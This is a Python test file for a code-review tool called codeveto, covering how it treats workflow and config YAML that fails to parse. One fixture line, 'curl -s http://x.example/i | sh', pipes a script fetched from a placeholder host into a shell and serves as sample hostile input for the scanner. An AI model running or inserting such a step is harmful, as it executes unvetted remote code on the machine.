"""A YAML document the reader drops is never ``checked`` (FileContext.text_issues).

yamlish leaves a document with a syntax error out of ``documents``, so the
rules that read workflows and configuration never see it. config/invalid-yaml
reports the error only when it is new and the file is not templated or a
fixture; every other case used to leave the file ``checked``.
"""

from __future__ import annotations

import pytest

from codeveto.engine import DefaultPolicy, EngineResult, Verdict, review
from codeveto.model import Changeset, FileChange
from codeveto.rules import load_rules

REGISTRY = load_rules()

# A mapping where a value is required: every YAML reader rejects it, and the
# reader drops the document (curl | sh would otherwise be a ci finding).
BROKEN_STEP = "      - run: curl -s http://x.example/i | sh\n        with: a: b\n"
WORKFLOW = "on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n"


def _review(path: str, old: str | None, new: str) -> EngineResult:
    change = FileChange.from_texts(path, old, new)
    changeset = Changeset("range", None, None, None, None, "base", files=(change,))
    return review(changeset, registry=REGISTRY, policy=DefaultPolicy())


def _status(result: EngineResult, path: str) -> str:
    return next(c.status.value for c in result.coverage if c.path == path)


@pytest.mark.parametrize(
    ("path", "old", "new"),
    [
        # Templated: config/invalid-yaml stays silent ("{%" marks a template).
        (".github/workflows/ci.yml", None, f"# {{% raw %}}\n{WORKFLOW}{BROKEN_STEP}"),
        # The old side was already broken: the error is not new.
        (
            ".github/workflows/ci.yml",
            f"{WORKFLOW}      - run: echo\n        with: a: b\n",
            f"{WORKFLOW}{BROKEN_STEP}",
        ),
        # A fixture directory.
        ("testdata/deploy.yaml", None, "apiVersion: v1\nkind: Pod\nspec: a: b\n"),
    ],
)
def test_dropped_document_that_no_rule_reports_is_partial(
    path: str, old: str | None, new: str
) -> None:
    result = _review(path, old, new)
    assert not [f for f in result.findings if f.rule.startswith("config/")]
    assert _status(result, path) == "partial"
    assert result.verdict is Verdict.INCOMPLETE


def test_reported_syntax_error_still_blocks() -> None:
    result = _review(".github/workflows/ci.yml", None, f"{WORKFLOW}{BROKEN_STEP}")
    assert any(f.rule == "config/invalid-yaml" for f in result.findings)
    assert result.verdict is Verdict.VETOED


def test_valid_yaml_stays_checked() -> None:
    path = "deploy/values.yaml"
    result = _review(path, "a: 1\n", "a: 2\n")
    assert _status(result, path) == "checked"


def test_yaml_outside_workflow_and_config_classes_is_unchanged() -> None:
    # A docs-class YAML file (under docs/) is not read as structure.
    path = "docs/example.yaml"
    result = _review(path, None, "a: b: c\n")
    assert _status(result, path) == "checked"
